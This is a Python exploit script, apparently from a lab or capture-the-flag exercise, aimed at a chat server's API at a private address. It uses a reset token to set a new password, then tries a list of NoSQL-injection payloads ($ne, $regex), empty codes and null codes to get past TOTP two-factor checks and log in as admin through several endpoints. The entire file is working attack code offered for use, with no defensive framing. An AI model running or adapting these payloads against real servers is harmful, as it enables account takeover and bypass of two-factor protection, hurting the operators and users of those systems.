import json
import requests
import time

url = "http://192.168.58.164:3000"
token = "uoxXHpGPjfE-ynTrFa1s_mIS7STQ09f8PwPXc-tGPbb"
new_pass = "P@ssw0rd123!"

session = requests.session()
session.headers = {"Content-Type": "application/json"}

path = "/api/v1/method.callAnon/resetPassword"

# Try different TOTP bypass methods
bypasses = [
    ("empty code", [token, new_pass, {"code": ""}]),
    ("null code", [token, new_pass, {"code": None}]),
    ("regex code", [token, new_pass, {"code": {"$regex": ".*"}}]),
    ("ne code", [token, new_pass, {"code": {"$ne": ""}}]),
    ("no 2fa obj", [token, new_pass, {"twoFactorCode": "000000"}]),
    ("2fa regex", [token, new_pass, {"twoFactorCode": {"$regex": ".*"}}]),
    ("2fa ne", [token, new_pass, {"twoFactorCode": {"$ne": ""}}]),
    ("extra false", [token, new_pass, False]),
    ("extra empty", [token, new_pass, ""]),
]

for name, params in bypasses:
    payload = {
        "msg": "method",
        "method": "resetPassword",
        "params": params,
    }
    r = session.post(url + path,
        json={"message": json.dumps(payload)})
    status = "OK" if "error" not in r.text else "FAIL"
    err = ""
    if "error" in r.text:
        try:
            msg = json.loads(json.loads(r.json()["message"]))
            err = msg.get("error", {}).get("error", "")
        except:
            err = r.text[:100]
    print(f"[{status}] {name}: {err}")
    if status == "OK":
        print(f"[+] SUCCESS! {r.text[:300]}")
        break
    time.sleep(1)

# Also try login with TOTP bypass
print("\n=== LOGIN TOTP BYPASS ===")
login_bypasses = [
    ("ne", {"user": "admin", "password": new_pass,
            "code": {"$ne": ""}}),
    ("regex", {"user": "admin", "password": new_pass,
               "code": {"$regex": ".*"}}),
    ("empty", {"user": "admin", "password": new_pass,
               "code": ""}),
    ("totp ne", {"user": "admin", "password": new_pass,
                 "totp": {"code": {"$ne": ""}}}),
]

for name, data in login_bypasses:
    r = requests.post(url + "/api/v1/login", json=data)
    if "authToken" in r.text:
        print(f"[+] LOGIN SUCCESS with {name}!")
        print(r.text[:300])
        break
    else:
        err = r.json().get("error", r.text[:80])
        print(f"[-] {name}: {err}")
    time.sleep(1)

# Try method.callAnon/login with bypass
print("\n=== METHOD CALL LOGIN ===")
mcl = [
    ("$ne pass", {
        "user": {"username": "admin"},
        "password": {"$ne": ""}
    }),
    ("hashed+ne", {
        "user": {"username": "admin"},
        "password": {"algorithm": "sha-256",
                     "digest": {"$ne": ""}}
    }),
]
for name, params in mcl:
    payload = {"msg": "method", "method": "login",
               "params": [params]}
    r = session.post(
        url + "/api/v1/method.callAnon/login",
        json={"message": json.dumps(payload)})
    if "error" not in r.text:
        print(f"[+] SUCCESS with {name}!")
        print(r.text[:300])
        break
    else:
        print(f"[-] {name}: {r.text[:120]}")
    time.sleep(1)
